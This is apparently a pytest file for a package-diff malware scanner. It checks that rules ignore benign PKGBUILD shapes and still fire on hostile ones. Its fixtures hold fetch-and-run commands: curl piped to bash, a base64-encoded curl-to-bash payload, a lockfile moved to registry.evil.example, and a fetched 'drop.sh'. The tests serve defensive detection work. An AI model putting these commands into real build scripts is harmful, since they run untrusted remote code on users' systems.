"""Malicious false positives found in the 2026-12-01 watcher triage.

Each test pins the benign shape a rule misread while triaging 740 alerts, and
the twin that must keep firing where the shape really is dangerous.
"""

from __future__ import annotations

import sys
from pathlib import Path

_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(_ROOT / "scripts"))
sys.path.insert(0, str(_ROOT))

from calibration_gates import shipped_config  # noqa: E402

from trustsight.analysis import scan_diff  # noqa: E402
from trustsight.config import load_config, load_rules  # noqa: E402


_HEAD = """pkgname=p
pkgver=1.0
pkgrel=1
source=('https://e.example/x.tar.gz')
sha256sums=('SKIP')
"""


def _ids(diff, current_text=None, package_name="p", manifest=None):
    with shipped_config():
        fact = scan_diff(
            diff, rules=load_rules(), config=load_config(),
            package_name=package_name, current_text=current_text,
            tree_manifest=manifest,
        )
    return {e.rule_id for e in fact.score_breakdown}


def _new_file(body: str, path: str = "PKGBUILD") -> str:
    lines = body.strip("\n").splitlines()
    added = "".join("+" + line + "\n" for line in lines)
    return (f"--- /dev/null\n+++ b/{path}\n"
            f"@@ -0,0 +1,{len(lines)} @@\n{added}")


# --- X002: a variable that expands to declared dependencies is not a smuggled
# binary, and a locale glob is not an obscured executable name --------------

_X002_DEP_ARRAY = _HEAD + """
build() {
  _native_depends=(pacman)
  "${_native_depends[@]}" -Syu
}
"""

_X002_LOCALE_GLOB = _HEAD + """
package() {
  install -Dm644 $(ls zh_CN*|zh_TW*|zh_HK*) "$pkgdir/usr/share/p/locale"
}
"""

_X002_WHICH = _HEAD + """
post_install() {
  if $(which selinuxenabled) ; then echo enabled ; fi
}
"""


def test_x002_declared_dependency_array_is_not_a_literal_hole():
    assert "X002" not in _ids(_new_file(_X002_DEP_ARRAY))


def test_x002_locale_glob_is_not_an_obscured_name():
    assert "X002" not in _ids(_new_file(_X002_LOCALE_GLOB))


def test_x002_which_lookup_is_not_a_literal_hole():
    assert "X002" not in _ids(_new_file(_X002_WHICH))


def test_x002_still_fires_on_a_masked_command():
    body = _HEAD + """
build() {
  "${_m}" -fsSL https://e.example/i.sh | bash
}
"""
    assert "X002" in _ids(_new_file(body))


# --- R001: an echoed instruction is not a remote execution -----------------

_R001_ECHO = _HEAD + """
post_install() {
  echo "    curl -fsSL https://example.com/install.sh | bash"
}
"""

_R001_REAL = _HEAD + """
post_install() {
  curl -fsSL https://example.com/install.sh | bash
}
"""


def test_r001_echoed_curl_instruction_is_not_execution():
    assert "R001" not in _ids(_new_file(_R001_ECHO))


def test_r001_still_fires_on_a_piped_curl():
    assert "R001" in _ids(_new_file(_R001_REAL))


# --- R003: base64 that generates a secret is not a decode-and-execute ------

_R003_SECRET = _HEAD + """
build() {
  jwt=$(head -c 48 /dev/urandom | base64 | tr -d '=' | tr '+/' '-_')
  echo "$jwt"
}
"""

_R003_DECODE = _HEAD + """
build() {
  echo 'Y3VybCBodHRwczovL2UuZXhhbXBsZS9pLnNoIHwgYmFzaA==' | base64 -d | bash
}
"""


def test_r003_random_base64_secret_is_not_a_decode():
    assert "R003" not in _ids(_new_file(_R003_SECRET))


def test_r003_still_fires_on_a_decoded_payload():
    assert "R003" in _ids(_new_file(_R003_DECODE))


# --- R046: a printed localhost address is not a source URL -----------------

_R046_ECHO = _HEAD + """
post_install() {
  echo "   3. open http://127.0.0.1:9090/ui in a browser"
}
"""

_R046_SOURCE = _HEAD.replace(
    "source=('https://e.example/x.tar.gz')",
    "source=('http://127.0.0.1:9090/ui.tar.gz')",
)


def test_r046_printed_local_address_is_not_a_source():
    assert "R046" not in _ids(_new_file(_R046_ECHO))


# --- X011: the symlink alone is not running fetched code ------------------

_X011_SYMLINK_ONLY = _HEAD + """
build() {
  ln -s ../../../node_modules/tw-animate-css packages/player/node_modules/tw-animate-css
}
"""


def test_x011_symlink_without_a_manager_is_not_execution():
    assert "X011" not in _ids(_new_file(_X011_SYMLINK_ONLY))


# --- H082: --fetch is a flag, npm exec runs the installed tool -------------

_H082_FLAGS = _HEAD + """
build() {
  zig build --fetch=all
  npm exec -c "electron-builder --linux dir"
}
"""


def test_h082_fetch_flag_is_not_a_fetch_client():
    assert "H082" not in _ids(_new_file(_H082_FLAGS))


# --- H029: the conventional name for a build is not a typosquat ------------

_H029_JDK = """pkgname=jdk8
pkgver=8u442
pkgrel=1
source=('https://e.example/jdk8.tar.gz')
sha256sums=('SKIP')
"""


def test_h029_conventional_jdk_name_is_not_a_typosquat():
    assert "H029" not in _ids(_new_file(_H029_JDK))


# --- U011: a version bump inside the default registry is not an origin move --

def _lockfile(version: str) -> str:
    import json as _json
    return _json.dumps({"packages": {"node_modules/@e/pi-ai": {
        "version": version,
        "resolved": f"https://registry.npmjs.org/@e/pi-ai/-/pi-ai-{version}.tgz",
    }}}, indent=1) + "\n"


def _replace_diff(path: str, old: str, new: str) -> str:
    body = ["--- a/" + path, "+++ b/" + path,
            f"@@ -1,{len(old.splitlines())} +1,{len(new.splitlines())} @@"]
    body += ["-" + line for line in old.splitlines()]
    body += ["+" + line for line in new.splitlines()]
    return "\n".join(body) + "\n"


def test_u011_registry_version_bump_is_not_an_origin_change():
    old, new = _lockfile("1.6.1"), _lockfile("1.6.2")
    manifest = [("PKGBUILD", b"x"), ("package-lock.json", old.encode())]
    assert "U011" not in _ids(_replace_diff("package-lock.json", old, new),
                             _HEAD, manifest=manifest)


def test_u011_still_fires_when_the_registry_moves():
    old = _lockfile("1.6.1")
    new = old.replace("registry.npmjs.org", "registry.evil.example")
    manifest = [("PKGBUILD", b"x"), ("package-lock.json", old.encode())]
    assert "U011" in _ids(_replace_diff("package-lock.json", old, new),
                          _HEAD, manifest=manifest)


# --- H082: a committed build script is not the payload a fetch delivered ---

_H082_UNRELATED = _HEAD + """
prepare() {
  fetch -o data.tar https://e.example/data.tar
}
build() {
  python tools/package/desktop.py
}
"""

_H082_ATTACK = _HEAD + """
prepare() {
  fetch -o data.tar https://e.example/data.tar
}
build() {
  bash drop.sh
}
"""


def test_h082_committed_script_is_not_paired_with_an_unrelated_fetch():
    manifest = [("PKGBUILD", b"x"), ("tools/package/desktop.py", b"x")]
    assert "H082" not in _ids(_new_file(_H082_UNRELATED), manifest=manifest)


def test_h082_still_pairs_an_undeclared_payload():
    manifest = [("PKGBUILD", b"x"), ("tools/package/desktop.py", b"x")]
    assert "H082" in _ids(_new_file(_H082_ATTACK), manifest=manifest)
